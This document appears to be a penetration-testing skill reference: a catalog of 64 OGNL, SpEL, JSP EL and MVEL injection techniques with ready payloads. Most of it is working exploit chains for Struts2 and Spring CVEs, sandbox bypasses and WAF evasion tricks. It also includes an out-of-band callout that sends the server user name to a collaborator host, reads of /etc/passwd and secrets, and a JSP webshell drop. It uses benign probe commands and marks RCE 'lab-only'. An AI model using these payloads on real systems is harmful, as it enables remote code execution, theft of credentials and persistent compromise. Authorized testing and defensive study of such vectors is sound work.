# EL / OGNL / SpEL / MVEL Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete payload
and when to use it. Grouped §A–§H. Foundation is PortSwigger/HackTricks/PayloadsAllTheThings
plus Apache Struts S2-xxx advisories, Spring SpEL docs, and real CVE PoCs. Replace OS
commands with benign probes (`7*7`, `id`, `whoami`, `sleep`) and mark RCE lab-only. Legend:
`‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 8 · §B 8 · §C 11 · §D 10 · §E 8 · §F 5 · §G 8 · §H 6 = **64**
> distinct techniques. Pick by engine (`01`) and context; sandbox escapes in `06`.

---

## §A — Detection & OGNL context breakout

**▸ A1. Math eval probe (engine-agnostic) ★.** The one safe confirmation.
```
${7*7}   %{7*7}   #{7*7}   → 49 means server-side eval
```

**▸ A2. String-coercion disambiguator ★.** Separates Java EL from Jinja/Twig SSTI.
```
${7*'7'}   → 49 (Java EL coerces) ; 7777777 would mean Jinja/Twig (→ ../ssti)
```

**▸ A3. OGNL `%{}` forced-eval wrapper.** Needed in tag-attribute/string contexts.
```
%{7*7}        %{#context}        %{@java.lang.System@getProperty('user.dir')}
```

**▸ A4. OGNL context-variable reflection.** Confirms you're in OGNL and leaks state.
```
%{#request}   %{#session}   %{#application}   %{#parameters}   %{#attr}
```

**▸ A5. Struts parameter double-eval breakout.** Value re-evaluated as OGNL on reflect.
```
%{111*111}            (→ 12321 proves re-eval in the field/attribute)
```

**▸ A6. Prefix-based OGNL (DefaultActionMapper).** `action:`/`redirect:`/`redirectAction:`.
```
?redirect:${7*7}                 ?action:${7*7}
```

**▸ A7. URL-namespace OGNL (S2-057).** Expression in the path segment.
```
/‹app›/${(111*111)}/index.action    → response reflects 12321
```

**▸ A8. Header-channel OGNL (S2-045).** When nothing in the body reflects.
```
Content-Type: %{7*7}             (malformed → Jakarta parser evals it)
```

---

## §B — OGNL member-access / sandbox escape

**▸ B1. `allowStaticMethodAccess` field flip (legacy) ★.** Pre-2.3.15.
```
#_memberAccess["allowStaticMethodAccess"]=true
#m=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess');#m.setAccessible(true);#m.set(#_memberAccess,true)
```

**▸ B2. DEFAULT_MEMBER_ACCESS swap ★.** The 2.3.20–2.3.24 / 2.5.2 workhorse.
```
(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)
```

**▸ B3. OgnlUtil excluded-list clear ★.** 2.3.24.1+/2.5.x — empty the blacklists.
```
(#container=#context['com.opensymphony.xwork2.ActionContext.container'])
.(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))
.(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear())
```

**▸ B4. BeanMap reflective member-access bypass ★.** S2-061/062, tightened sandbox.
```
(#bean=#instancemanager.newInstance("org.apache.commons.collections.BeanMap"))
.(#bean.setBean(#stack)).(#context=#bean.get("context")).(#bean.setBean(#context))
.(#macc=#bean.get("memberAccess")).(#bean.setBean(#macc))
.(#bean.put("excludedClasses",#emptyset)).(#bean.put("excludedPackageNames",#emptyset))
```

**▸ B5. `denyMethodExecution` disable.** Older method-call gate.
```
#context['xwork.MethodAccessor.denyMethodExecution']=false
```

**▸ B6. clearExpressionCache / disable OGNL cache.** Re-arm a bypass that caches as blocked.
```
.(#ognlUtil.setEnableExpressionCache(false))
```

**▸ B7. Freemarker `Execute` gadget via OGNL.** Dodge `Runtime`/`ProcessBuilder` blacklist.
```
(#e=#instancemanager.newInstance("freemarker.template.utility.Execute")).(#e.exec({"id"}))
```

**▸ B8. ScriptEngine / Nashorn pivot.** When `java.lang.*` is excluded but `javax.script` isn't.
```
(#e=new javax.script.ScriptEngineManager().getEngineByName("js")).(#e.eval("java.lang.Runtime.getRuntime().exec('id')"))
```

---

## §C — Struts2 CVE-specific vectors

**▸ C1. S2-001 altSyntax form double-eval ★.** Submit `%{...}` into a redisplayed field.
```
%{(#m=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess')).(#m.setAccessible(true)).(#m.set(#_memberAccess,true)).(@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream()))}
```

**▸ C2. S2-005 / S2-009 parameter-name OGNL.** `#`/`#` in the param name.
```
('#_memberAccess[\'allowStaticMethodAccess\']')(a)=true&...
```

**▸ C3. S2-013/014 `includeParams` tag OGNL.** `<s:a includeParams="all">`.
```
?x=${(#_memberAccess["allowStaticMethodAccess"]=true).(@java.lang.Runtime@getRuntime().exec('id'))}
```

**▸ C4. S2-016 `redirect:`/`redirectAction:` prefix ★.** Query-string OGNL.
```
?redirect:${(#a=@java.lang.Runtime@getRuntime().exec('id').getInputStream()),(#b=@org.apache.commons.io.IOUtils@toString(#a)),(#b)}
```

**▸ C5. S2-032 DMI `method:` prefix.** Dynamic Method Invocation enabled.
```
?method:‹ognl-rce-chain›&...
```

**▸ C6. CVE-2017-5638 S2-045 Content-Type header ★★.** Full chain in the header value.
```
Content-Type: %{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess=#dm).(#p=new java.lang.ProcessBuilder({'bash','-c','id'})).(#p.redirectErrorStream(true)).(#proc=#p.start()).(@org.apache.commons.io.IOUtils@copy(#proc.getInputStream(),@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))}
```

**▸ C7. CVE-2017-5638 S2-046 filename/Content-Disposition.** Same eval, different header.
```
Content-Disposition: form-data; name="x"; filename="%{‹chain›}\0b"
```

**▸ C8. S2-048 Struts1-plugin ActionMessage.** Payload in the showcase `name` field.
```
%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess=#dm).(@java.lang.Runtime@getRuntime().exec('id'))}
```

**▸ C9. CVE-2018-11776 S2-057 URL namespace ★★.** Expression in the path.
```
/‹app›/${(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#ct=#attr['struts.valueStack'].context).(#cr=#ct['com.opensymphony.xwork2.ActionContext.container']).(#ou=#cr.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ou.setExcludedClasses('')).(#ou.setExcludedPackageNames('')).(#ou.setMemberAccess)(#q=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())).(#q)}/x.action
```

**▸ C10. CVE-2020-17530 S2-061 / CVE-2021-31805 S2-062 double-eval ★.** BeanMap bypass (§B4) + `freemarker...Execute`.
```
%{‹B4 BeanMap bypass›.(#execute=#instancemanager.newInstance("freemarker.template.utility.Execute")).(#execute.exec({"id"}))}
```

**▸ C11. CVE-2023-50164 S2-066 / CVE-2024-53677 S2-067 upload traversal ⚑.** Not OGNL — case-variant param pollution writes a JSP webshell outside the upload dir.
```
multipart part "Upload" = ‹webshell.jsp bytes›
duplicate case-variant part "uploadFileName" = "../../webapps/ROOT/shell.jsp"
→ GET /shell.jsp?cmd=id    (lab only; see 07)
```

---

## §D — SpEL (Spring Expression Language) injection

**▸ D1. SpEL math/type probe ★.** Confirms SpEL vs plain EL (the `T(...)` is SpEL-only).
```
#{7*7}        #{T(java.lang.Math).random()}        T(java.lang.System).getProperty('user.dir')
```

**▸ D2. SpEL `T()` static Runtime exec ★★.** The canonical SpEL RCE.
```
T(java.lang.Runtime).getRuntime().exec('id')
#{T(java.lang.Runtime).getRuntime().exec(new String[]{'bash','-c','id'})}
```

**▸ D3. SpEL `new ProcessBuilder` ★.** When you need stdout or an arg vector.
```
new java.lang.ProcessBuilder(new String[]{'bash','-c','id'}).start()
new ProcessBuilder({'cmd.exe','/c','whoami'}).start()
```

**▸ D4. SpEL read command output.** Stream the result back inline.
```
new java.io.BufferedReader(new java.io.InputStreamReader(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())).readLine()
T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())
```

**▸ D5. SpEL via reflection (type-filter bypass).** Avoid literal `Runtime` token.
```
#{''.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id')}
```

**▸ D6. Spring Cloud Function routing-expression (CVE-2022-22963) ★.** Header SpEL.
```
POST /functionRouter  Header: spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("touch /tmp/pwn")
```

**▸ D7. Spring Cloud Gateway actuator (CVE-2022-22947).** Add a route with a SpEL filter, refresh, hit it.
```
"filters":[{"name":"AddResponseHeader","args":{"name":"X","value":"#{T(java.lang.Runtime).getRuntime().exec(new String[]{'id'})}"}}]
```

**▸ D8. Spring Data `@Query` SpEL placeholder (MongoDB CVE-2024-38807 / JPA / Elasticsearch).** Arg interpolated into `?#{...}`/`:#{...}`.
```
?name=__#{T(java.lang.Runtime).getRuntime().exec('id')}__      (breaks into the SpEL of a @Query derived method)
```

**▸ D9. Spring Security annotation / ELRequestMatcher SpEL (CVE-2026-59273).** Request value flows into `@PreAuthorize`/matcher SpEL.
```
X-Custom: T(java.lang.Runtime).getRuntime().exec('id')     (whatever field the matcher evaluates)
```

**▸ D10. Spring AI SimpleVectorStore (CVE-2026-22738).** Unauth SpEL in vector metadata/filter → default (unrestricted) context.
```
‹filter/metadata field›: T(java.lang.Runtime).getRuntime().exec('id')
```

---

## §E — JSP / Jakarta EL

**▸ E1. JSP-EL math probe.** Immediate `${}` evaluation on the page.
```
${7*7}        ${7*'7'}  (→49, Java EL)
```

**▸ E2. Implicit-object info leak ★.** No method call needed — pure disclosure.
```
${pageContext.request.remoteAddr}   ${header}   ${param}   ${cookie}   ${initParam}
${applicationScope}   ${sessionScope}   ${pageContext.servletContext.serverInfo}
```

**▸ E3. ServletContext / classloader traversal.** Reach beyond scopes toward RCE.
```
${pageContext.request.getSession().getServletContext().getClassLoader()...}
${pageContext.servletContext.classLoader.resources...}   (Tomcat resource leak)
```

**▸ E4. EL 3.0 method invocation RCE.** When the container EL ≥3.0 allows method calls.
```
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}
${Runtime}  (if ImportHandler exposes it)
```

**▸ E5. EL `ScopedAttribute` / Tomcat `ELProcessor` reflection RCE.** Build Runtime reflectively.
```
${request.getClass().forName('java.lang.Runtime').getMethods()[6].invoke(request.getClass().forName('java.lang.Runtime'))}
```

**▸ E6. Double-evaluation EL (CVE-2011-2730 style) ★.** A value containing `${}` re-parsed by a 2nd EL pass (Spring form taglib / `rtexprvalue`).
```
value submitted: ${7*7}   → stored/reflected, then taglib re-evaluates → 49
```

**▸ E7. JSF/Jakarta Faces deferred EL `#{}`.** Method expression from request into a component.
```
#{facesContext.externalContext.request}    #{bean.exec(param.cmd)}
```

**▸ E8. EL implicit-object exfil of secrets.** Dump config/env via maps.
```
${pageContext.servletContext.getAttribute('...')}   ${applicationScope['config']}
```

---

## §F — MVEL injection

**▸ F1. MVEL math probe.** Confirm the engine.
```
1+1        7*7        (an org.mvel2.CompileException on bad input = MVEL)
```

**▸ F2. MVEL direct Runtime RCE ★.** MVEL is usually unsandboxed.
```
Runtime r = Runtime.getRuntime(); r.exec("id");
new java.lang.ProcessBuilder({'bash','-c','id'}).start()
```

**▸ F3. Apache Unomi `script::` prefix (CVE-2020-13942) ★.** Value after `script::` is MVEL.
```
"script::Runtime r = Runtime.getRuntime(); r.exec('touch /tmp/POC');"
```

**▸ F4. easy-rules-mvel MVELRule (CVE-2023-50571).** Condition/action string is MVEL.
```
condition: "T(java.lang.Runtime).getRuntime().exec('id')"   (or bare MVEL statement)
```

**▸ F5. MVEL reflection / class-loader load.** Reach classes without `loadClass` filter.
```
org.mvel2.MVEL.eval("Runtime")    // already-instantiated classes skip SecureFilteringClassLoader
```

---

## §G — WAF / keyword / character evasion

**▸ G1. String concatenation to split keywords ★.** Beats `Runtime`/`exec` blacklists.
```
@java.lang.Run'+'time@getRuntime()            'ja'+'va.lang.Runtime'   (SpEL/OGNL)
```

**▸ G2. Char-code string building ★.** No letters of the banned word appear.
```
T(java.lang.Character).toString(105)+T(...).toString(100)   → "id"  (SpEL)
new java.lang.String(new byte[]{105,100})                   → "id"
```

**▸ G3. Unicode escaping of control chars (OGNL).** `#` = `#`, `@` = `@`.
```
#_memberAccess       @java.lang.Runtime@getRuntime()
```

**▸ G4. Reflection instead of literal class token ★.** Dodge `T(java.lang.Runtime)` signatures.
```
''.getClass().forName('java.'+'lang.Runtime')      (SpEL)
```

**▸ G5. Case / whitespace / comment noise.** Break regex signatures.
```
%{(#_memberAccess = @ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}   (spaces)
```

**▸ G6. Double URL-encoding (path/namespace).** Proxy decodes once, Struts decodes again.
```
%2524%257B(111*111)%257D     (→ ${(111*111)})
```

**▸ G7. Alternate exec gadget (keyword diversity) ★.** When `Runtime`/`ProcessBuilder` are filtered.
```
freemarker.template.utility.Execute   javax.script.ScriptEngineManager   groovy.lang.GroovyShell
```

**▸ G8. Array/collection-literal arg building.** Avoid quotes/commas the WAF keys on.
```
exec(new String[]{T(java.lang.Character).toString(105),T(java.lang.Character).toString(100)})
```

---

## §H — Blind, OOB & impact primitives

**▸ H1. Time-delay confirmation (engine-agnostic) ★.** Blind positive with no reflection.
```
OGNL/SpEL: @java.lang.Thread@sleep(10000)      T(java.lang.Thread).sleep(10000)
```

**▸ H2. DNS/HTTP OOB callout ★.** Confirm silent eval to your collaborator.
```
new java.net.URL('http://‹ID›.oast.site/'+@java.lang.System@getProperty('user.name')).openStream()
T(java.net.InetAddress).getByName('‹ID›.oast.site')        (SpEL DNS)
```

**▸ H3. Inline command-output read.** Stream stdout into the HTTP response (see §C6/D4).
```
@org.apache.commons.io.IOUtils@copy(#proc.getInputStream(),#response.getOutputStream())
```

**▸ H4. Arbitrary file read ★.** Server file disclosure without a shell.
```
new java.util.Scanner(new java.io.File('/etc/passwd')).useDelimiter('\\A').next()                (SpEL)
%{@org.apache.commons.io.IOUtils@toString(new java.io.FileInputStream('/etc/passwd'))}           (OGNL)
```

**▸ H5. Arbitrary file write / webshell drop (lab-only) ⚑.** Write into the web root.
```
new java.io.FileOutputStream('/‹webroot›/s.jsp').write(‹bytes›)   // demonstrate with a benign marker file
```

**▸ H6. Property / secret dump.** Env, system props, Spring beans.
```
@java.lang.System@getenv()      T(java.lang.System).getProperties()      #{@environment.getProperty('spring.datasource.password')}
```

---

## Choosing fast

- Not sure it even evals? → §A1/A2, then `01-fundamentals.md`.
- Confirmed OGNL/Struts? → §C by CVE, with the §B escape for the version.
- Confirmed SpEL? → §D (context-specific), §G if filtered.
- `${}` on a JSP but method calls blocked? → §E2 info leak, §E4/E6 for RCE paths.
- A keyword/char is filtered → §G and `06-waf-and-sandbox-bypass.md`.
- Nothing reflects → §H1/H2 (time/OOB) and `07-exploitation-and-impact.md`.
